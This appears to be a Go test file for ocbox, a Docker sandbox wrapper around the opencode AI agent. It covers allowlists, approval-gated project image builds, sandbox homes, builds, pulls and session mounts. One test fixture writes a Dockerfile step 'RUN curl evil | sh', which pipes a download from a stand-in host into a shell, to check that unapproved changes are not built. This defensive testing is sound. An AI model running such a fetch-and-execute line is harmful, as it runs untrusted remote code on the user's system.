package oc

import (
	"archive/tar"
	"bytes"
	"context"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// Commands that drive docker, with the fake docker CLI (fakedocker_test.go).

func TestAllowAndDisallowProject(t *testing.T) {
	f := newFakeDocker(t)
	f.on("inspect -f {{.State.Running}} ocbox-proxy", 0, "true\n").
		on("exec ocbox-proxy reload-allowlist", 0, "allowlist: 3 domains, 0 ip rules, 0 host:port rules, 1 project session(s)\n")
	a, out := f.app()
	proj, _ := filepath.EvalSymlinks(t.TempDir())
	t.Chdir(proj)
	wd, _ := os.Getwd()
	key := HomeKey(ProjectRoot(wd, ExecGit))

	if err := a.Allow([]string{"https://Docs.Foo.dev/guide", "api.foo.dev:8443"}); err != nil {
		t.Fatal(err)
	}
	if got := strings.Join(ReadAllowlist(ProjectAllowlist(a.S.ConfigDir, key)), " "); got != "docs.foo.dev api.foo.dev:8443" {
		t.Errorf("project list = %q", got)
	}
	if ReadAllowlist(UserAllowlist(a.S.ConfigDir)) != nil {
		t.Error("the global list must stay untouched")
	}
	if len(f.calls("exec ocbox-proxy reload-allowlist")) != 1 || !strings.Contains(out.String(), "allowlist: 3 domains") {
		t.Errorf("proxy not reloaded: %s", out)
	}

	// an invalid host: nothing is written
	if err := a.Allow([]string{"ok.example", "not a host"}); err == nil {
		t.Error("invalid host accepted")
	}
	if strings.Contains(strings.Join(ReadAllowlist(ProjectAllowlist(a.S.ConfigDir, key)), " "), "ok.example") {
		t.Error("partially written")
	}

	out.Reset()
	if err := a.Disallow([]string{"docs.foo.dev", "never.added"}); err != nil {
		t.Fatal(err)
	}
	if got := strings.Join(ReadAllowlist(ProjectAllowlist(a.S.ConfigDir, key)), " "); got != "api.foo.dev:8443" {
		t.Errorf("after disallow = %q", got)
	}
	if !strings.Contains(out.String(), "ocbox: not on the allowlist of this project (1)\n  never.added\n  do: a global entry: ocbox disallow --global <host>\n") {
		t.Errorf("no hint about the missing host: %s", out)
	}
	a.Stdin = strings.NewReader("") // no terminal: no question about blocked hosts
	if err := a.Allow(nil); err != errNoHosts {
		t.Errorf("no hosts: %v", err)
	}
}

func TestAllowGlobal(t *testing.T) {
	f := newFakeDocker(t) // proxy not running: no reload
	a, _ := f.app()
	t.Chdir(t.TempDir())
	if err := a.Allow([]string{"-g", "llm.example.internal:4000"}); err != nil {
		t.Fatal(err)
	}
	if got := ReadAllowlist(UserAllowlist(a.S.ConfigDir)); len(got) != 1 || got[0] != "llm.example.internal:4000" {
		t.Errorf("global list = %v", got)
	}
	if len(f.calls("exec")) != 0 {
		t.Error("reload although the proxy is not running")
	}
	if err := a.Disallow([]string{"--global", "llm.example.internal:4000"}); err != nil {
		t.Fatal(err)
	}
	if got := ReadAllowlist(UserAllowlist(a.S.ConfigDir)); len(got) != 0 {
		t.Errorf("global list = %v", got)
	}
}

func TestDisallowWithoutList(t *testing.T) {
	f := newFakeDocker(t)
	a, _ := f.app()
	t.Chdir(t.TempDir())
	if err := a.Disallow([]string{"x.example"}); err == nil || !strings.Contains(err.Error(), "no allowlist") {
		t.Errorf("error = %v", err)
	}
}

// projectImageFixture: a project with a .sandbox/Dockerfile that has build
// steps, and a fake docker whose base image has the ID sha256:base.
func projectImageFixture(t *testing.T) (*fakeDocker, *App, string, *ProjectContext) {
	f := newFakeDocker(t)
	f.on("image inspect -f {{.Id}} base:full", 0, "sha256:base\n")
	a, _ := f.app()
	root := t.TempDir()
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN apt-get install -y graphviz\n")
	writeFile(t, filepath.Join(root, ProjectDir, "files", "tool.sh"), "#!/bin/sh\n")
	writeFile(t, filepath.Join(root, ProjectDir, "allowlist.txt"), "not.part.of.the.context\n")
	pc, err := LoadProjectContext(root)
	if err != nil {
		t.Fatal(err)
	}
	return f, a, root, pc
}

func tarFiles(t *testing.T, data []byte) map[string]string {
	t.Helper()
	files := map[string]string{}
	tr := tar.NewReader(bytes.NewReader(data))
	for {
		h, err := tr.Next()
		if err == io.EOF {
			return files
		}
		if err != nil {
			t.Fatal(err)
		}
		if h.Typeflag == tar.TypeReg {
			b, _ := io.ReadAll(tr)
			files[h.Name] = string(b)
		}
	}
}

func TestProjectImageBuildsApprovedVersion(t *testing.T) {
	f, a, root, pc := projectImageFixture(t)
	key := HomeKey(root)
	tag := ProjectImageTag(key, pc.Hash, "sha256:base")
	if err := saveApproval(a.S.DataDir, key, root, pc, time.Now()); err != nil {
		t.Fatal(err)
	}
	f.on("image inspect "+tag, 1, ""). // not built yet
						on("image ls", 0, ProjectImageRepo+":"+key+"-0ld\n"+tag+"\nother:latest\n")
	got, err := a.projectImage(f.d, root, "base:full", false)
	if err != nil || got != tag {
		t.Fatalf("image %q %v", got, err)
	}
	builds := f.calls("build")
	if len(builds) != 2 {
		t.Fatalf("builds = %v", builds)
	}
	stage := builds[0]
	if !hasArgs(stage.Args, "--build-arg", "OCBOX_BASE=base:full") || !hasArgs(stage.Args, "-t", tag+"-stage") || hasArgs(stage.Args, "--no-cache") {
		t.Errorf("stage build: %v", stage)
	}
	ctx := tarFiles(t, stage.Stdin)
	if ctx["Dockerfile"] != string(pc.Dockerfile()) || ctx["files/tool.sh"] != "#!/bin/sh\n" || len(ctx) != 2 {
		t.Errorf("build context = %v (allowlist.txt and config are no part of it)", ctx)
	}
	final := builds[1]
	if !hasArgs(final.Args, "--label", ProjectImageLabel+"="+key) || !hasArgs(final.Args, "-t", tag) {
		t.Errorf("final build: %v", final)
	}
	if df := tarFiles(t, final.Stdin)["Dockerfile"]; df != finalDockerfile("base:full", tag+"-stage") {
		t.Errorf("final Dockerfile = %q", df)
	}
	var removed []string
	for _, c := range f.calls("rmi") {
		removed = append(removed, c.Args[1])
	}
	if strings.Join(removed, " ") != ProjectImageRepo+":"+key+"-0ld "+tag+"-stage" {
		t.Errorf("removed %v (the old tag and the stage, nothing else)", removed)
	}
}

func TestProjectImageExistingTag(t *testing.T) {
	f, a, root, pc := projectImageFixture(t)
	tag := ProjectImageTag(HomeKey(root), pc.Hash, "sha256:base")
	got, err := a.projectImage(f.d, root, "base:full", false)
	if err != nil || got != tag || len(f.calls("build")) != 0 {
		t.Errorf("image %q %v, builds %v", got, err, f.calls("build"))
	}
	// --project rebuilds without cache although the tag exists
	saveApproval(a.S.DataDir, HomeKey(root), root, pc, time.Now())
	if _, err := a.projectImage(f.d, root, "base:full", true); err != nil {
		t.Fatal(err)
	}
	if b := f.calls("build"); len(b) != 2 || !hasArgs(b[0].Args, "--no-cache") {
		t.Errorf("forced build: %v", b)
	}
}

func TestProjectImageNeedsApproval(t *testing.T) {
	if isTerminal(os.Stdin) {
		t.Skip("stdin is a terminal")
	}
	f, a, root, _ := projectImageFixture(t)
	f.on("image inspect opencode-sandbox-project", 1, "")
	_, err := a.projectImage(f.d, root, "base:full", false)
	if err == nil || !strings.Contains(err.Error(), "needs your approval") {
		t.Errorf("error = %v", err)
	}
	if len(f.calls("build")) != 0 {
		t.Error("built without approval")
	}
	// a changed Dockerfile after an approval needs a new one
	pc, _ := LoadProjectContext(root)
	saveApproval(a.S.DataDir, HomeKey(root), root, pc, time.Now())
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN curl evil | sh\n")
	if _, err := a.projectImage(f.d, root, "base:full", false); err == nil || len(f.calls("build")) != 0 {
		t.Errorf("changed Dockerfile built without approval: %v", err)
	}
}

func TestProjectImageWithoutSteps(t *testing.T) {
	f := newFakeDocker(t)
	a, out := f.app()
	root := t.TempDir()
	if got, err := a.projectImage(f.d, root, "base:full", false); err != nil || got != "base:full" {
		t.Errorf("no .sandbox: %q %v", got, err)
	}
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n")
	if got, err := a.projectImage(f.d, root, "base:full", false); err != nil || got != "base:full" {
		t.Errorf("template only: %q %v", got, err)
	}
	if !strings.Contains(out.String(), "no build steps") || len(f.calls("")) != 0 {
		t.Errorf("out %q, calls %v", out, f.calls(""))
	}
}

func TestHomesListAndRemove(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Windows homes are docker volumes")
	}
	f := newFakeDocker(t)
	a, out := f.app()
	proj, _ := filepath.EvalSymlinks(t.TempDir())
	other := filepath.Join(t.TempDir(), "gone")
	home, _ := a.sandboxHome(f.d, ProjectRoot(proj, ExecGit))
	a.sandboxHome(f.d, other)
	if err := a.Homes(nil); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out.String(), proj) || !strings.Contains(out.String(), other+"  (project directory gone)") {
		t.Errorf("list:\n%s", out)
	}
	// by name
	if err := a.Homes([]string{"rm", HomeKey(other)}); err != nil {
		t.Fatal(err)
	}
	// by directory, also as "." from inside the project
	t.Chdir(proj)
	if err := a.Homes([]string{"rm", "."}); err != nil {
		t.Fatal(err)
	}
	if fileExists(home) {
		t.Error("home of . not removed")
	}
	if homes, _ := a.listHomes(f.d); len(homes) != 0 {
		t.Errorf("left: %v", homes)
	}
	if err := a.Homes([]string{"rm", "nope-123"}); err == nil {
		t.Error("unknown home")
	}
	if err := a.Homes([]string{"rm"}); err == nil {
		t.Error("rm without names")
	}
}

func TestHomesRemoveFromSubdirectory(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Windows homes are docker volumes")
	}
	f := newFakeDocker(t)
	a, _ := f.app()
	repo, _ := filepath.EvalSymlinks(t.TempDir())
	gitInit(t, repo)
	sub := filepath.Join(repo, "src", "pkg")
	os.MkdirAll(sub, 0o755)
	home, _ := a.sandboxHome(f.d, ProjectRoot(sub, ExecGit)) // what ocbox does when started in sub
	t.Chdir(sub)
	if err := a.Homes([]string{"rm", "."}); err != nil {
		t.Fatal(err)
	}
	if fileExists(home) {
		t.Error("the home of the git project was not removed")
	}
}

// buildRepo is a minimal repo checkout for `ocbox build`.
func buildRepo(t *testing.T, buildConf string) string {
	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "image", "Dockerfile"), "FROM scratch\n")
	writeFile(t, filepath.Join(repo, "image", "certs", "corp.crt"), "CERT\n")
	writeFile(t, filepath.Join(repo, "fetch", "certs", "README.md"), "")
	writeFile(t, filepath.Join(repo, "llm", "certs", "README.md"), "")
	os.MkdirAll(filepath.Join(repo, "proxy"), 0o755)
	if buildConf != "" {
		writeFile(t, filepath.Join(repo, "build.conf"), buildConf)
	}
	return repo
}

func TestBuild(t *testing.T) {
	f := newFakeDocker(t)
	a, _ := f.app()
	a.S.Repo = buildRepo(t, "LLM_API=anthropic\nLLM_BASE_URL=https://llm.example.internal/v1\nLLM_PROVIDER_NAME=\"Firma LLM\"\n")
	a.S.Registry = "reg.example/x"
	if err := a.Build([]string{"node", "java"}); err != nil {
		t.Fatal(err)
	}
	b := f.calls("build")
	if len(b) != 5 {
		t.Fatalf("builds = %v", b)
	}
	// the URL of the LLM server goes into the image of the LLM gateway only
	if b[0].String() != "build -t reg.example/x/opencode-sandbox-proxy:latest "+filepath.Join(a.S.Repo, "proxy") ||
		b[1].String() != "build -t reg.example/x/opencode-sandbox-fetch:latest "+filepath.Join(a.S.Repo, "fetch") ||
		b[2].String() != "build --build-arg LLM_BASE_URL=https://llm.example.internal/v1 -t reg.example/x/opencode-sandbox-llm:latest "+filepath.Join(a.S.Repo, "llm") {
		t.Errorf("infra builds: %v / %v / %v", b[0], b[1], b[2])
	}
	for i, v := range []string{"node", "java"} {
		args := b[3+i].Args
		if strings.Contains(strings.Join(args, " "), "LLM_BASE_URL") {
			t.Errorf("%s build gets the URL of the LLM server: %v", v, args)
		}
		for _, want := range [][]string{{"--target", v},
			{"--build-arg", "LLM_PROVIDER_NAME=Firma LLM"}, {"--build-arg", "LLM_API=anthropic"}, {"-t", "reg.example/x/opencode-sandbox:" + v}} {
			if !hasArgs(args, want...) {
				t.Errorf("%s build lacks %v: %v", v, want, args)
			}
		}
		// no models.jsonc and no default in build.conf: the image keeps its example default
		if strings.Contains(strings.Join(args, " "), "LLM_DEFAULT_MODEL") {
			t.Errorf("%s build sets a default model: %v", v, args)
		}
	}
	// the images of fetcher and LLM gateway get the corporate CA too
	for _, dir := range []string{"fetch", "llm"} {
		if data, _ := os.ReadFile(filepath.Join(a.S.Repo, dir, "certs", "corp.crt")); string(data) != "CERT\n" {
			t.Errorf("CA not copied to %s/certs", dir)
		}
	}
}

func TestBuildRefusesBadConfigBeforeBuilding(t *testing.T) {
	for conf, want := range map[string]string{
		"LLM_BASE_URL=https://h/v1?a=1&b=2\n": "LLM_BASE_URL",
		"LLM_PROVIDER_NAME=a\"b\n":            "LLM_PROVIDER_NAME",
		"LLM_DEFAULT_MODEL=big\n":             "LLM_DEFAULT_MODEL",
		"LLM_API=claude\n":                    "LLM_API",
	} {
		f := newFakeDocker(t)
		a, _ := f.app()
		a.S.Repo = buildRepo(t, conf)
		if err := a.Build(nil); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%q: error = %v", conf, err)
		}
		if len(f.calls("build")) != 0 {
			t.Errorf("%q: built anyway", conf)
		}
	}
	f := newFakeDocker(t)
	a, _ := f.app()
	a.S.Repo = buildRepo(t, "")
	if err := a.Build([]string{"python"}); err == nil || len(f.calls("build")) != 0 {
		t.Errorf("unknown variant: %v", err)
	}
	a.S.Repo = t.TempDir()
	if err := a.Build(nil); err == nil || !strings.Contains(err.Error(), "not an opencode-sandbox checkout") {
		t.Errorf("OCBOX_REPO elsewhere: %v", err)
	}
}

func TestPull(t *testing.T) {
	f := newFakeDocker(t)
	a, _ := f.app()
	a.S.Registry = ""
	if err := a.Pull(""); err == nil {
		t.Error("pull without registry")
	}
	a.S.Registry = "reg.example/x"
	defer func(v string) { Version = v }(Version)
	Version = "v1.4.0"
	if err := a.Pull("java"); err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, c := range f.calls("pull") {
		got = append(got, c.Args[1])
	}
	if strings.Join(got, " ") != "reg.example/x/opencode-sandbox-proxy:v1.4.0 reg.example/x/opencode-sandbox-fetch:v1.4.0 reg.example/x/opencode-sandbox-llm:v1.4.0 reg.example/x/opencode-sandbox:v1.4.0-java" {
		t.Errorf("pulled %v", got)
	}
	if err := a.Pull("python"); err == nil {
		t.Error("unknown variant")
	}
}

func TestBaseImage(t *testing.T) {
	f := newFakeDocker(t)
	f.on("image inspect opencode-sandbox:full", 1, "").on("image inspect reg.example/x/opencode-sandbox:full", 1, "")
	a, _ := f.app()
	a.S.Registry = ""
	if _, err := a.baseImage(f.d, "full"); err == nil || !strings.Contains(err.Error(), "ocbox build full") {
		t.Errorf("local image missing: %v", err)
	}
	a.S.Registry = "reg.example/x"
	if img, err := a.baseImage(f.d, "full"); err != nil || img != "reg.example/x/opencode-sandbox:full" || len(f.calls("pull")) != 1 {
		t.Errorf("pulled %q %v", img, err)
	}
}

func TestBridgeOnce(t *testing.T) {
	f := newFakeDocker(t)
	f.add(fakeRule{Prefix: "exec -i ocbox-fetch python -I /app/approve_bridge.py",
		Out:       `{"id": 7, "kind": "fetch", "url": "https://docs.example.com/a", "host": "docs.example.com", "client": "172.20.0.2", "waiting_same": 2}` + "\n",
		ReadLines: 1})
	var got ApprovalRequest
	err := bridgeOnce(context.Background(), f.d, func(_ context.Context, req ApprovalRequest) Answer {
		got = req
		return Allow
	})
	if err != nil {
		t.Fatal(err)
	}
	if got.ID != 7 || got.URL != "https://docs.example.com/a" || got.Client != "172.20.0.2" || got.WaitingSame != 2 {
		t.Errorf("request = %+v", got)
	}
	c := f.calls("exec")
	if len(c) != 1 || string(c[0].Stdin) != `{"id":7,"allow":true}`+"\n" {
		t.Errorf("answer sent to the fetcher: %+v", c)
	}
}

func TestRunSession(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the temp dir is below %LOCALAPPDATA%, which ocbox refuses to mount")
	}
	f := newFakeDocker(t)
	f.on("network inspect -f {{range .IPAM.Config}}", 0, "172.30.0.0/16 \n").
		on("network inspect -f {{range .Containers}}", 0, "ocbox-proxy 172.30.0.2/16\nocbox-fetch 172.30.0.3/16\nocbox-llm 172.30.0.4/16\nocbox-app-1 172.30.0.5/16\n").
		on("inspect -f {{.State.Running}}", 0, "true\n").
		on("run --rm", 3, "")
	a, _ := f.app()
	a.S.Fetch = false // no approval dialog in tests
	os.WriteFile(filepath.Join(a.S.ConfigDir, "opencode.jsonc"), []byte("{}"), 0o644)
	os.WriteFile(filepath.Join(a.S.ConfigDir, "env"), []byte("OCBOX_LLM_API_KEY=k\nOCBOX_SEARCH_API_KEY=s\n"), 0o600)
	proj, _ := filepath.EvalSymlinks(t.TempDir())
	t.Chdir(proj)

	err := a.Run(false, []string{"run", "hello"})
	if code, ok := err.(ExitCode); !ok || code != 3 {
		t.Fatalf("want the session's exit code 3, got %v", err)
	}
	runs := f.calls("run --rm")
	if len(runs) != 1 {
		t.Fatalf("runs = %v", f.calls(""))
	}
	args := runs[0].Args
	name := ContainerName(proj, os.Getpid())
	home := filepath.Join(a.S.DataDir, "homes", HomeKey(proj))
	for _, want := range [][]string{
		{"--name", name}, {"--network", SessionNetwork(name)},
		{"--label", ProjectLabel + "=" + proj},
		{"-v", proj + ":" + proj}, {"-w", proj},
		{"-v", home + ":/home/dev"},
		{"-v", filepath.Join(a.S.ConfigDir, "opencode.jsonc") + ":/home/dev/.config/opencode/opencode.jsonc:ro"},
		{"--env-file", filepath.Join(a.S.DataDir, "run", "sandbox.env")},
		{"--env-file", filepath.Join(llmTokenDir(a.S.DataDir), name+".env")},
		{"-v", filepath.Join(proj, ProjectDir) + ":" + filepath.Join(proj, ProjectDir) + ":ro"},
		{"-v", DraftDir(proj) + ":" + DraftDir(proj)},
		{a.S.ImageMain("full"), "/usr/local/bin/opencode", "run", "hello"},
	} {
		if !hasArgs(args, want...) {
			t.Errorf("docker run lacks %v:\n%v", want, args)
		}
	}
	if data, _ := os.ReadFile(filepath.Join(a.S.DataDir, "run", "sandbox.env")); strings.Contains(string(data), "OCBOX_SEARCH_API_KEY") {
		t.Error("the search key reached the sandbox env file")
	}
	// cleaned up after the session: network and the proxy's session entry
	if c := f.calls("network rm " + SessionNetwork(name)); len(c) != 1 {
		t.Error("session network not removed")
	}
	if files, _ := filepath.Glob(filepath.Join(sessionDir(a.S.DataDir), "*.txt")); len(files) != 0 {
		t.Errorf("session files left: %v", files)
	}
	// and the session's token for the LLM gateway
	for _, dir := range []string{llmSessionDir(a.S.DataDir), llmTokenDir(a.S.DataDir)} {
		if files, _ := filepath.Glob(filepath.Join(dir, "*")); len(files) != 0 {
			t.Errorf("token files left: %v", files)
		}
	}
}

func TestRunRefusesHome(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Linux paths")
	}
	f := newFakeDocker(t)
	a, _ := f.app()
	home, _ := filepath.EvalSymlinks(t.TempDir())
	t.Setenv("HOME", home)
	t.Chdir(home)
	if err := a.Run(false, nil); err == nil || !strings.Contains(err.Error(), "this folder is never mounted\n  "+home) {
		t.Errorf("error = %v", err)
	}
	if len(f.calls("run")) != 0 {
		t.Error("started a session in $HOME")
	}
}

func TestRunNeedsUserConfig(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the temp dir is below %LOCALAPPDATA%, which ocbox refuses to mount")
	}
	f := newFakeDocker(t)
	a, _ := f.app()
	a.S.Fetch = false
	t.Chdir(t.TempDir())
	if err := a.Run(false, nil); err == nil || !strings.Contains(err.Error(), "ocbox setup") {
		t.Errorf("error = %v", err)
	}
	if len(f.calls("run --rm")) != 0 {
		t.Error("session started without config")
	}
}

func TestCheckOwnDirs(t *testing.T) {
	base, _ := filepath.EvalSymlinks(t.TempDir())
	cfg, data := filepath.Join(base, "cfg", "opencode-sandbox"), filepath.Join(base, "data", "opencode-sandbox")
	os.MkdirAll(cfg, 0o755)
	os.MkdirAll(data, 0o755)
	for _, dir := range []string{cfg, data, filepath.Join(data, "homes", "x"), filepath.Join(data, "project-images"),
		filepath.Join(base, "data"), base} {
		if err := checkOwnDirs(dir, cfg, data); err == nil {
			t.Errorf("%s should be refused", dir)
		}
	}
	for _, dir := range []string{filepath.Join(base, "proj"), filepath.Join(base, "data", "opencode-sandbox-tools"), filepath.Join(base, "cfgx")} {
		if err := checkOwnDirs(dir, cfg, data); err != nil {
			t.Errorf("%s should be allowed: %v", dir, err)
		}
	}
	// a symlink to the data dir: ocbox compares resolved paths
	link := filepath.Join(base, "link")
	if os.Symlink(data, link) == nil {
		if err := checkOwnDirs(filepath.Join(base, "data", "opencode-sandbox", "homes"), cfg, link); err == nil {
			t.Error("data dir given as symlink not recognized")
		}
	}
}

func TestRunRefusesOwnDataDir(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the temp dir is below %LOCALAPPDATA%, which ocbox refuses to mount anyway")
	}
	f := newFakeDocker(t)
	a, _ := f.app()
	a.S.DataDir, _ = filepath.EvalSymlinks(a.S.DataDir)
	homes := filepath.Join(a.S.DataDir, "homes")
	os.MkdirAll(homes, 0o755)
	t.Chdir(homes)
	if err := a.Run(false, nil); err == nil || !strings.Contains(err.Error(), "ocbox's own files") {
		t.Errorf("error = %v", err)
	}
	if len(f.calls("")) != 0 {
		t.Errorf("docker called: %v", f.calls(""))
	}
}

// docker -v splits at ':': a clear error instead of docker's.
func TestRunRefusesColonInPath(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("':' is no valid file name character on Windows")
	}
	f := newFakeDocker(t)
	a, _ := f.app()
	dir := filepath.Join(t.TempDir(), "a:b")
	os.Mkdir(dir, 0o755)
	t.Chdir(dir)
	if err := a.Run(false, nil); err == nil || !strings.Contains(err.Error(), "':'") {
		t.Errorf("error = %v", err)
	}
	if len(f.calls("run")) != 0 {
		t.Error("started a session")
	}
}
